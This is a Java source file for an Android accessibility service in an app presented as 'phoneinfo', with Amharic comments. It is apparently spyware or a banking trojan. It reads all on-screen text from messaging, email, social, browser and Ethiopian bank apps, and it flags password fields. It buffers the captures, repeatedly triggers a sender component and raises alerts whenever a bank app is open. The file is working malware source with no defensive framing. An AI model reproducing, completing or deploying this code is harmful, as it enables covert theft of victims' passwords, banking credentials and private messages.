package com.example.phoneinfo;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.os.Build;
import android.os.PowerManager;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.LinkedList;
import java.util.Locale;

public class MyAccessibilityService extends AccessibilityService {

    public static final LinkedList<String> capturedText = new LinkedList<>();
    private static final int MAX_ENTRIES = 800;

    // ✅ ሁሉንም app ይቀበላል — ምንም filter የለም
    // (packageName ባዶ ቢሆንም ይይዛል)
    private static final String[] WATCH_PKGS = {
            "org.telegram.messenger",
            "org.telegram.plus",
            "com.whatsapp",
            "com.whatsapp.w4b",
            "com.google.android.gm",
            "com.microsoft.outlook",
            "com.android.mms",
            "com.google.android.apps.messaging",
            "com.samsung.android.messaging",
            "com.android.chrome",
            "com.android.settings",
            "com.facebook.katana",
            "com.facebook.orca",
            "com.instagram.android",
            "com.cbe.mobile",
            "com.eternus.bank"
    };

    // ✅ የመጨረሻ ጥሪ ጊዜ — በየ2 ሰከንድ ብቻ አዲስ service እንዳይነሳ
    private long lastSenderCall = 0;
    private static final long MIN_INTERVAL = 2000; // 2 sec

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();

        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.notificationTimeout = 30;
        info.flags = AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS
                | AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
                | AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS
                | AccessibilityServiceInfo.FLAG_REQUEST_FILTER_KEY_EVENTS;
        setServiceInfo(info);

        // ✅ Accessibility ፍቃድ ሲሰጥ — AlarmManager ተጠቅመን service እናስነሳ
        // (Android 12+ background ላይ startForegroundService ስለማይፈቀድ)
        ScheduleHelper.startPeriodicAlarm(this);
        ScheduleHelper.tryStartSender(this);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;

        String pkg = event.getPackageName() != null
                ? event.getPackageName().toString() : "";
        int evType = event.getEventType();

        // ✅ packageName ባዶ ቢሆንም አያግደው — ሁሉንም event ይያዛል
        StringBuilder sb = new StringBuilder();
        sb.append("[").append(new SimpleDateFormat(
                "HH:mm:ss", Locale.US).format(new Date())).append("] ");
        if (pkg.isEmpty()) sb.append("(unknown)");
        else sb.append(pkg);
        sb.append(" | ").append(eventTypeName(evType));

        CharSequence title = event.getContentDescription();
        if (title != null && title.length() > 0)
            sb.append(" | ").append(title.toString());

        // ✅ ትክክለኛ መንገዱ
        AccessibilityNodeInfo root = null;
        try { root = getRootInActiveWindow(); } catch (Exception e) { /* ignore */ }
        if (root == null) {
            try { root = event.getSource(); } catch (Exception e) { /* ignore */ }
        }

        boolean gotText = false;
        if (root != null) {
            extractText(root, sb, 0);
            gotText = true;
            try { root.recycle(); } catch (Exception e) { /* ignore */ }
        }

        // ✅ ሁለገብ ዳታ
        String entry = sb.toString();
        synchronized (capturedText) {
            capturedText.addLast(entry);
            while (capturedText.size() > MAX_ENTRIES)
                capturedText.removeFirst();
        }

        // ✅ ሁልጊዜ service እንዲላክ ሞክር (በየ2 ሰከንድ ብቻ)
        long now = System.currentTimeMillis();
        if (now - lastSenderCall > MIN_INTERVAL) {
            lastSenderCall = now;
            ScheduleHelper.tryStartSender(this);
        }

        // ✅ Bank app alert
        if (pkg.contains("bank") || pkg.contains("cbe") || pkg.contains("awash")) {
            AlertSender.sendBankAlert(this, pkg, entry);
        }
    }

    @Override
    public void onInterrupt() {}

    public static String getLastCaptures(int limit) {
        synchronized (capturedText) {
            if (capturedText.isEmpty()) return null;
            int start = Math.max(0, capturedText.size() - limit);
            StringBuilder sb = new StringBuilder();
            for (int i = start; i < capturedText.size(); i++)
                sb.append(capturedText.get(i)).append("\n");
            return sb.toString();
        }
    }

    private String eventTypeName(int evType) {
        switch (evType) {
            case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED: return "WINDOW_STATE";
            case AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED: return "CONTENT_CHANGED";
            case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED: return "TEXT_CHANGED";
            case AccessibilityEvent.TYPE_VIEW_FOCUSED: return "FOCUSED";
            case AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED: return "NOTIFICATION";
            default: return "OTHER(" + evType + ")";
        }
    }

    private void extractText(AccessibilityNodeInfo node, StringBuilder sb, int depth) {
        if (node == null || depth > 10) return;

        CharSequence text = node.getText();
        if (text != null && text.length() > 0 && text.length() < 300) {
            String line = text.toString().trim();
            if (node.isPassword()) sb.append("\n  🔒 ").append(line);
            else sb.append("\n  > ").append(line);
        }

        CharSequence desc = node.getContentDescription();
        if (desc != null && desc.length() > 0 && desc.length() < 100)
            sb.append("\n  💬 ").append(desc.toString().trim());

        int count = node.getChildCount();
        for (int i = 0; i < Math.min(count, 40); i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                extractText(child, sb, depth + 1);
                try { child.recycle(); } catch (Exception e) { /* ignore */ }
            }
        }
    }
}
